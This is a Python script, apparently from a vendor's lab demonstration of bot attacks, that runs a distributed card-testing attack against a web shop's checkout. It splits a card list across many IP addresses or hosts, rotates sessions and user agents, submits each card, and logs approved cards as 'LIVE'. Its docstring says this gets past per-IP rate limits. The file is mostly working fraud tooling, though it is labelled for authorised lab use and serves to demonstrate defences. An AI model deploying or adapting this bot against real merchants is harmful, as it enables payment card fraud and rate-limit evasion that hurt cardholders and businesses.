#!/usr/bin/env python3
"""Tier 3 -- the same patient bot, arriving from everywhere at once.

Tier 2 defeats a per-IP rate limit by being slow. Tier 3 defeats it by being
plural: twenty-four sources sending eight cards an hour each is one source
sending nearly two hundred, and not one of them ever approaches a threshold
written for a single shopper. Rate limiting fails here for a different reason
than it fails against tier 2, which is why both belong in the demo -- the first
shows that the control buys time, the second shows that it was never measuring
the right thing.

Run it one of two ways:

  One host, many addresses:
      python3 t3_swarm.py --egress bind --bind-ips 10.0.0.4,10.0.0.5,10.0.0.6

  Many hosts, one address each, no coordinator:
      python3 t3_swarm.py --shard 7 --shards 24

Sharding needs no control channel. build_dump() is deterministic in
(count, secret, seed), so every node generates the identical dump and takes a
disjoint slice of it. --count is the size of the WHOLE dump, not the node's
share: --count 480 --shards 24 gives each node twenty cards. Pass every node
the same --seed.

Expected result against Brute Force Prevention: it walks straight through, at
full aggregate speed rather than tier 2's crawl. Expected result against Bot
Protection: it ends exactly where tier 2 ends, because a TLS fingerprint is
wrong from any number of addresses. That is the honest shape of this rung --
distribution beats the controls that count, not the controls that look.

AUTHORISED LABORATORY USE ONLY. Simulates payment card fraud; run only
against systems you own or have written permission to test. See NOTICE.

Copyright 2026 Barracuda Networks, Inc. Licensed under the Apache License 2.0.
"""

import random
import time

import requests

import labcards
from t2_slowroll import new_session


def main():
    parser = labcards.base_parser(__doc__.splitlines()[0])
    parser.add_argument("--shard", type=int, default=0,
                        help="this node's index, 0-based (default: 0)")
    parser.add_argument("--shards", type=int, default=1,
                        help="how many nodes are splitting the dump (default: 1)")
    parser.add_argument("--rate", type=float, default=0.2,
                        help="requests per second FOR THIS NODE; the aggregate is "
                             "this times --shards (default: 0.2)")
    parser.add_argument("--cards-per-session", type=int, default=5,
                        help="cards per cookie jar before the identity rotates")
    args = parser.parse_args()
    labcards.preflight(args)

    if args.shards < 1 or not 0 <= args.shard < args.shards:
        raise SystemExit(f"--shard must be in 0..{max(args.shards - 1, 0)} for "
                         f"--shards {args.shards}")

    # Seed per shard so nodes do not march in lockstep through identical UA
    # choices and identical jitter. The dump itself still comes from the shared
    # --seed, which is what keeps the slices disjoint.
    rng = random.Random((args.seed or 0) + args.shard)
    egress = labcards.build_egress(args, rng)

    dump = labcards.build_dump(args.count, args.secret, args.seed)[args.shard::args.shards]
    base = args.target.rstrip("/")
    checkout_url = base + "/checkout"
    tally = labcards.Tally()
    started = time.time()
    interval = 1.0 / args.rate if args.rate > 0 else 0.0

    print(f"tier 3: shard {args.shard}/{args.shards}, {len(dump)} of {args.count} cards "
          f"at {args.rate}/s against {checkout_url}")
    print(f"egress: {egress.describe()}")
    if args.shards > 1:
        print(f"aggregate across the swarm: {args.rate * args.shards:.1f}/s\n")
    else:
        print()

    session = None
    for index, record in enumerate(dump):
        if index % args.cards_per_session == 0:
            if session:
                session.close()
                egress.rotate()
            session = new_session(rng, args.target, args, egress)
            try:
                session.get(base + "/", timeout=args.timeout)
            except requests.RequestException:
                pass

        try:
            form = session.get(checkout_url, timeout=args.timeout)
            fields = labcards.harvest_form_fields(form.text)
            fields.update({
                "cardholder": "A Shopper",
                "card_number": record["pan"],
                "exp_month": record["exp_month"],
                "exp_year": record["exp_year"],
                "cvv": record["cvv"],
                "postcode": "SW1A 1AA",
            })
            response = session.post(checkout_url, data=fields,
                                    headers={"Referer": checkout_url},
                                    timeout=args.timeout, allow_redirects=False)
            outcome = labcards.classify(response.status_code, response.text)
        except requests.RequestException as exc:
            outcome = labcards.classify_exception(exc)
            print(f"  {record['pan']}  {outcome}: {type(exc).__name__}")

        tally.add(outcome, record)
        if outcome == "approved":
            print(f"  {record['pan']}  exp {record['exp_month']}/{record['exp_year']}  "
                  f"cvv {record['cvv']}  LIVE")
        elif outcome in ("blocked", "challenge"):
            print(f"  {record['pan']}  {outcome}")

        time.sleep(max(0.0, interval * rng.uniform(0.6, 1.4)))

    if session:
        session.close()
    print(tally.summary(time.time() - started))
    labcards.save_live(args.out, tally.live)


if __name__ == "__main__":
    main()
